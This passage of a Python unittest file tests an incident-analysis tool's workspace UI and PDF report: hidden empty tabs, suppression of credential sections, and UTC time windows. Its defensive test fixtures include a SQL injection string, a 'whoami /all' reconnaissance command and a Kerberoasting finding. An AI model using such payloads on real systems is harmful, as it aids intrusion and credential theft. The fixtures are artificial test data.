        for b in synth_assess["blast_radius"]:
            if b.get("tier") == "compromise":
                self.assertFalse(str(b.get("chain_blocked") or "").startswith("Out of time order"))

    def test_empty_module_tabs_hidden_in_css_js_template_and_export(self):
        """Empty conditional dock tabs (HTTP & Network, PowerShell & Win, Kerberos & Auth) must stay
        hidden in CSS (not overridden by display:inline-flex), JS, live template, and offline export."""
        from voyager.analyzers import incident as inc_mod

        css = (ROOT / "app" / "static" / "css" / "workspace.css").read_text(encoding="utf-8")
        from voyager.analyzers.incident.pages import workspace_js
        js = workspace_js()     # app/static/js/workspace/*.js joined in load order
        tpl = (ROOT / "app" / "templates" / "workspace.html").read_text(encoding="utf-8")
        self.assertIn(".ws [hidden] { display: none !important; }", css)
        self.assertIn(".ws-dock-tabs button[hidden] { display: none; }", css)
        self.assertIn('b.style.display = visible ? "" : "none";', js)
        for tab in ("http", "powershell", "kerberos", "creds"):
            self.assertIn(f'data-tab="{tab}" role="tab" hidden', tpl)
        html_out = inc_mod.export_page("Tab Test", "", marked=[], snap={"title": "Tab Test", "keys": [], "period": [0, 0]})
        for tab in ("http", "powershell", "kerberos", "creds"):
            self.assertIn(f'data-tab="{tab}" role="tab" hidden', html_out)

    def test_zero_credentials_hides_tab_exec_entry_jump_button_and_pdf_section(self):
        """Release 18.63: when 0 credentials are disclosed (e.g. Kerberos RC4/AS-REP alerts without
        clear-text leaks), hide the Credentials tab, omit 'Credentials in clear' from Executive Summary,
        suppress the jump-to-Credentials button, and omit the empty Credentials PDF section & TOC entry."""
        from voyager.analyzers import incident as inc_mod
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod

        # 1. Kerberos win.rc4 step has phase=='credentials' but model['creds']==[] -> no 'Credentials in clear'
        step = {
            "n": 1, "phase": "credentials", "hosts": ["dc01.example"], "sigs": {}, "patterns": [],
            "f": {"title": "RC4 service tickets", "rule": "win.rc4", "t0": 1700000100.0, "t1": 1700000200.0,
                  "source": "win · security"},
        }
        model = {
            "steps": [step], "context": [], "creds": [], "entry": None, "sign": None,
            "episodes": {"start": None, "all": [], "chain": [], "threads": []},
        }
        summ = dict(inc_mod.summary({}, model))
        self.assertNotIn("Credentials in clear", summ)
        ans = ws_mod._structured_answers({}, model, {"start": None, "all": []})
        self.assertFalse(any(a.get("key") == "credentials_in_clear" for a in ans))

        # 2. PDF report hides stale '0 clear credential(s) disclosed' card & omits Credentials section + TOC
        stale_snap = {
            "title": "Zero Creds Case", "keys": ["alice"], "period": [1700000100.0, 1700000200.0],
            "written": 1700000200.0, "kpis": {"episodes_signal": 1, "high_sev_count": 1, "clear_creds_count": 0},
            "answers": [
                {"key": "how_it_started", "label": "How it started", "sev": "info", "headline": "Started on dc01.example"},
                {"key": "credentials_in_clear", "label": "Credentials in clear", "sev": "high",
                 "headline": "0 clear credential(s) disclosed", "metrics": ["0 in clear"], "bullets": []},
            ],
            "series": {}, "episodes": [], "relations": [], "entities": [], "logons": {},
            "http_analysis": {}, "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Zero Creds Case", stale_snap, creds=[], marked=[])
        self.assertNotIn("0 clear credential(s) disclosed", page)
        self.assertNotIn('id="sec-creds"', page)
        self.assertNotIn('href="#sec-creds"', page)
        self.assertNotIn("<h2>Credentials found</h2>", page)
        self.assertIn("1 summary cards", page)

        # 3. Workspace JS hides creds tab, stale 0-cred answer card, and Open Credentials Triage jump button
        from voyager.analyzers.incident.pages import workspace_js
        js = workspace_js()     # app/static/js/workspace/*.js joined in load order
        self.assertIn('setTab("creds", "Credentials", credCnt, clearCredCnt > 0, hasCreds);', js)
        self.assertIn("function shouldHideAnswerCard(a)", js)
        self.assertIn('const showCredJump = (a.key === "credentials_in_clear" || a.key === "assessment") && credsVisible;', js)

    def test_module_timestamps_and_windows_rendered_in_pdf_and_workspace_js(self):
        """Release 18.62: Kerberos, PowerShell/Win, HTTP/Network, Credentials, and Logon account cards
        surface UTC timestamps and time windows in both PDF report and Workspace JS (with fallback
        when older snapshots lack stats.t0/t1)."""
        from voyager.analyzers.incident import pdf_report

        t0 = 1700000100.0  # 2023-11-14 22:15:00 UTC
        t1 = 1700000460.0  # 2023-11-14 22:21:00 UTC
        snap = {
            "title": "Timestamps Case",
            "keys": ["alice"],
            "period": [t0, t1],
            "written": t1,
            "kpis": {"episodes_signal": 1, "high_sev_count": 1},
            "answers": [],
            "series": {},
            "episodes": [],
            "relations": [],
            "entities": [],
            "logons": {
                "accounts": [{
                    "account": "alice", "ok": 4, "bad": 1, "locked": 0, "after_lock": False,
                    "first_t": t0, "last_t": t1, "is_compromised": False, "compromise_reasons": ["failed then successful logon"],
                    "targets": [], "actions": [], "activity_sources": [], "co_entities": [], "hourly_summary": {},
                }],
            },
            "http_analysis": {
                "stats": {"total_http_events": 12, "stages": {"exploitation": 1}},
                "items": [{
                    "stage": "exploitation", "sev": "high", "category": "sqli", "category_label": "SQL Injection",
                    "site": "app.example", "uri_path": "/api/v1/query", "param": "id", "decoded": "1 UNION SELECT 1",
                    "source_ips": ["198.51.100.12"], "requests": 7, "t0": t0, "t1": t1,
                }],
            },
            "windows_analysis": {
                "stats": {"total_windows_events": 20, "ps_events": 4, "ps_groups": 1, "decoded_payloads": 1, "applocker_blocked": 1},
                "powershell_groups": [{
                    "severity": "high", "count": 2, "t0": t0, "t1": t1,
                    "categories": ["encoded_command"], "summary": "Encoded PowerShell",
                    "effective_text": "whoami /all", "accounts": ["alice"], "hosts": ["ws01.example"],
                }],
                "logon_chains": [{
                    "max_sev": "high", "account": "alice", "host": "ws01.example", "logon_id": "0x2a1",
                    "src_ip": "198.51.100.12", "logon_type_label": "Network", "t_logon": t0,
                    "executions": [{"t": t0 + 30.0, "effective_text": "whoami /all"}],
                }],
                "applocker": [{
                    "verdict": "blocked", "policy": "Script", "file_path": r"C:\Temp\demo.ps1",
                    "rule": "Default Deny", "count": 1, "t0": t1, "t1": t1,
                }],
            },
            "kerberos_analysis": {
                "stats": {"total_auth_events": 10, "tgs_requests": 3, "rc4_tickets": 1, "explicit_4648": 1, "preauth_failures": 1},
                "findings": [{
                    "severity": "high", "rule": "kerb.kerberoasting", "title": "Potential Kerberoasting",
                    "attack_id": "T1558.003", "count": 3, "summary": "RC4 TGS requests",
                    "accounts": ["alice"], "src_ips": ["198.51.100.12"], "services": ["MSSQLSvc/db01.example"],
                    "t0": t0, "t1": t1,
                }],
                "spn_targets": [{
                    "service": "MSSQLSvc/db01.example", "account": "alice", "count": 3,
                    "rc4_count": 1, "aes_count": 2, "src_ips": ["198.51.100.12"], "t0": t0, "t1": t1,
                }],
                "explicit_targets": [{
                    "target_server": "db01.example", "process": "powershell.exe",
                    "subject_account": "alice", "target_account": "svc_db", "count": 1, "t0": t0 + 60.0, "t1": t0 + 60.0,
                }],
                "kerb_failures": [{
                    "event_id": 4771, "status_code": "0x18", "status_name": "KDC_ERR_PREAUTH_FAILED",
                    "meaning": "Bad password", "account": "alice", "src_ips": ["198.51.100.12"],
                    "count": 1, "t0": t1, "t1": t1,
                }],
            },
            "indicators": [],
            "actions": [],
            "scope": [],
        }
        creds = [{
            "ref": "K1", "cred_type": "API Key", "value": "tok_demo_99112233", "verdict": "token",
            "account": "alice", "hosts": ["app.example"], "channels": ["log"], "sources": ["app · log"],
            "steps": [], "samples": [], "t0": t0, "t1": t1,
        }]

        html_page = pdf_report.render_pdf_report("Timestamps Case", snap, creds=creds, marked=[])
        # All 4 module sections + credentials include Window (UTC) and formatted timestamps
        self.assertGreaterEqual(html_page.count("<th>Window (UTC)</th>"), 7)
        self.assertIn("2023-11-14 22:15 UTC → 22:21 UTC", html_page)
        self.assertIn("2023-11-14 22:15:00 UTC → 22:21:00 UTC", html_page)
        self.assertIn("Logon: 2023-11-14 22:15:00 UTC", html_page)
        self.assertIn("[2023-11-14 22:15:30 UTC]", html_page)
        self.assertIn("AppLocker Script &amp; Blocked Executions", html_page)
        self.assertIn("198.51.100.12", html_page)
        self.assertIn("SQL Injection", html_page)
        self.assertIn("<b>Span:</b> 2023-11-14 22:15 UTC → 22:21 UTC", html_page)

        from voyager.analyzers.incident.pages import workspace_js
        js = workspace_js()     # app/static/js/workspace/*.js joined in load order
        self.assertIn("function utcSpan(t0, t1, sec)", js)
        self.assertGreaterEqual(js.count('"Window (UTC)"'), 8)


if __name__ == "__main__":
    unittest.main()
